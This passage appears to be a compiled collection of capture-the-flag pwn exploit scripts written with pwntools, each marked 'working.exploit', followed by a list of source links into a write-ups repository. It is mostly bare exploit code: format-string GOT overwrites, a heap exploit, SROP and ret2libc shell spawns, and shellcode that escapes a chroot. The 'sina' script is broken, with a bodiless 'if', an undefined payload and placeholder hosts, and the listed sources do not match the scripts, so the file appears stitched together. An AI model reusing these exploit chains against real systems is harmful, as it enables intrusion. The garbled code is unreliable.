p.send(payload.ljust(64,'\x00'))
payload = hex(exe.address+0x1441)+' 2'
p.send(payload.ljust(64,'\x00'))
payload = hex(exe.address+0x1440)+' 2'
p.send(payload.ljust(64,'\x00'))
# now when the program will exits, it will dump flag..
p.send('11'.ljust(64,'\x00'))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("endless_queue_patched")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "hctf.hackappatoi.com", "10002"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

exe.address = int(rcu('number ', ' '),10) - 0x1209
logleak('exe base', exe.address)

target = exe.address+0x1742

sla('> ','n')
sla('> ', fmtstr_payload(8, {exe.got['putchar']: target}))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("heap_baby")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "hctf.hackappatoi.com", "10006"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def create(pos, name):
  sla('> ','1')
  sa(': ',name)

def free(pos):
  sla('> ','2')
  sla('> ', str(pos))

def check():
  sla('> ','3')
  sla('> ', '0')

create(0,'quotidianabirra!')
create(0,'quotidianabirra!')
check()

p.sendline('id;cat flag*')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./minimal_bar')
#libc = ELF('./libc.so.6')
#rop = ROP(exe)

host, port = "hctf.hackappatoi.com", "10004"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

frame = SigreturnFrame(arch="amd64", kernel="amd64")
frame.rax = 59
frame.rdi = 0x404000
frame.rsi = 0
frame.rdx = 0
frame.rsp = 0x404000
frame.rip = 0x40109a
frame = bytes(frame)

payload = 'A'*8+p64(0x404008)+p64(0x40102c)+p64(0x404008)+p64(0x40109a)+frame
sa('> ', payload)
payload2 = '/bin/sh\x00'+'A'*7
sa('>', payload2)
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("sina_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

# shortcuts
def logbase(): print("libc base = %#x" % libc.address)
def logleak(name, val):  print(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "{target_ip}", "30674"

limit=0
if args.DOCKER:
  p = remote("127.0.0.1", 30000)
  limit=2
else:
  p = remote("{target_ip}", 30000)
  # at some points they add pow to their server, so resolve it
  p.recvuntil("compute '", drop=True)
  q= process(p.recvuntil("'", drop=True), shell=True)
  q.recvuntil('hashcash token: ', drop=True)
  hash = q.recvuntil('\n', drop=True)
  p.sendline(hash)
  q.close()
  limit=1

while True:
  if args.DOCKER:
    sla('$ ', './sina')
#    sla('$ ', 'strace -ivt -xx -s 64 -o log1 ./sina')		# some tracing always usefull sometimes, need to copy strace static binary in initramfs
  else:
    sla('$ ', './sina')
  # use _dl_fini link_map trick to return to main and leak addresses for libc,main, stack
  payload1 = '%8c%32$hhn.%1$p..%3$p..%13$p.'
  sla('\r\n', payload1.ljust(0x3f,' '))
  exe.address = int(rcu('.0x', '.'),16)-0x4040
  logleak('prog base', exe.address)
  libc.address = int(rcu('.', '.'),16)-0xfda22
  logbase()
  stack = int(rcu('.', '.'),16) - 0x110
  logleak('stack', stack)
  # we wait the libc ASLR lower 32bits are small , to no receive gigabytes of data back
  if (((libc.address>>24) & 0xff)>limit):
    p.sendline('%p')
  else:
    break

# set stack address for overwriting return address, and do a second ret2main
low1 = ((exe.address+0x1159)-0x11b8)&0xffff
low2 = ((stack-0x100) & 0xffff)
if (low1>3)
stack2 = stack-0x168

# put shellcode at end of ROP, map stack rwx, and execute the shellcode to exit chroot
offset = 33
# map stack rwx and jump to shellcode (with a nopsled for security)
payload += p64(pop_rdi)+p64(stack2 & 0xfffffffffffff000)+p64(pop_rsi)+p64(0x2000)+p64(pop_rdx)+p64(7)+p64(pop_rax)+p64(7)+p64(add_eax_3)+p64(syscall)+p64(stack2+(17*8))
payload += b'\x90'*128+asm("".join([shellcraft.mkdir("lol", 0o755), shellcraft.chroot("lol"), shellcraft.chroot("../../../../../../../../../../../../../../../.."), shellcraft.sh()]))

# escape 0x7f for remote payload, because of qemu or strace...
payloadc = b''
for c in payload:
  payloadc += b'\x16'+c

p.sendline(payloadc)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="i386", os="linux")
context.log_level = 'debug'

exe = ELF("emojifier")
libc = ELF('/lib/i386-linux-gnu/libc.so.6')

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "challs.ifctf.fibonhack.it", "10025"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

sla('emotions:\n\n', b'\x00'+b':sob:'*16+b'AA'+p32(0x0804c000)+p32(0x804c874)+p32(exe.sym[b'puts'])+p32(0x8049904)+p32(exe.got['puts']))
p.recvuntil('bop.', drop=True)
p.recvuntil('#\n', drop=True)

buff = p.recvuntil('\n',drop=True)
print(hexdump(buff))

libc.address = u32(buff[0:4]) - libc.sym['puts']
logbase()

payload = b'\x00'+b':sob:'*16+b'AA'+p32(0x0804c000)+p32(0x804c874)+p32(libc.sym[b'system'])+p32(libc.sym[b'exit'])+p32(next(libc.search(b'/bin/sh')))
sl(payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `404CTF.2023/pwn/Cache-cache/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2023/pwn/Cache-cache/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2023/pwn/Debordement.du.Velocipede.Mecanique/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2023/pwn/Protocole.de.lecture.de.fichiers.simplifie/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2023/pwn/une_citation_pas_comme_les_autres/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2023/pwn/une_citation_pas_comme_les_autres2/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/BSides.Algiers.2023/pwn/just.pwnme/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/BSides.Algiers.2023/pwn/unaligned/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Balsn.CTF.2023/pwn/BabyPwn2023/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2023/pwn/http2/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2023/pwn/may.the.fifth/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2023/pwn/may.the.forth/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2023/pwn/pterodactyle/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2023/pwn/robot/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Google.CTF.Quals.2023/pwn/write-flag-where.series/write-flag-where/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Google.CTF.Quals.2023/pwn/write-flag-where.series/write-flag-where2/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hackappatoi.CTF.2022/pwn/endless_queue/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hackappatoi.CTF.2022/pwn/heap_baby/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hackappatoi.CTF.2022/pwn/minimal_bar/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hitcon.Quals.2023/pwn/Full.Chain.-.Wall.Sina/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/ifctf.fibonhack.CTF.2023/pwn/emojifier/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
